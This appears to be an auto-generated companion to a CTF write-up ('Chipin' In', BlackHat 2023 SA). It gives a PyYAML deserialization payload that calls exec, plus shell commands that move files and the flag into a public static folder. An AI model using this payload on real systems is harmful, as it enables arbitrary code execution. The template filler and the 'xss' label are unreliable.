# Chipin' In

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-10CEFCE2770F5106`
> Repository: JawadPy/BlackHat-2023-SA
> Original path: Chipin in/solution/README.md
> Source: https://github.com/JawadPy/BlackHat-2023-SA/blob/5555f4170e05d085347087ee860a26273d07e08b/Chipin%20in/solution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** BlackHat 2023 SA
**Difficulty:** 

## Description

Public blackhat 2023 sa write-up for writeup template.

## Concept

Public blackhat 2023 sa write-up for writeup template.

## Objective

Reproduce the documented solution for writeup template and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
!!python/object/new:Warning
state:
  extend: !!python/name:exec
listitems: 'Any Python Code'

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
import os; os.system("ls -la > log.txt; mv log.txt /static/log.txt")
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
ls -la > log.txt; mv log.txt /static/log.txt
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
mv flag.txt /static/flag.txt
```

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** !!python/object/new:Warning
state:
extend: !!python/name:exec
listitems: 'Any Python Code'

## Source

- Repository: `JawadPy/BlackHat-2023-SA`
- Path: `Chipin in/solution/README.md`
- Commit: `5555f4170e05d085347087ee860a26273d07e08b`
- URL: https://github.com/JawadPy/BlackHat-2023-SA/blob/5555f4170e05d085347087ee860a26273d07e08b/Chipin%20in/solution/README.md
- Source: https://github.com/JawadPy/BlackHat-2023-SA/blob/5555f4170e05d085347087ee860a26273d07e08b/Chipin%20in/solution/chipinin.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
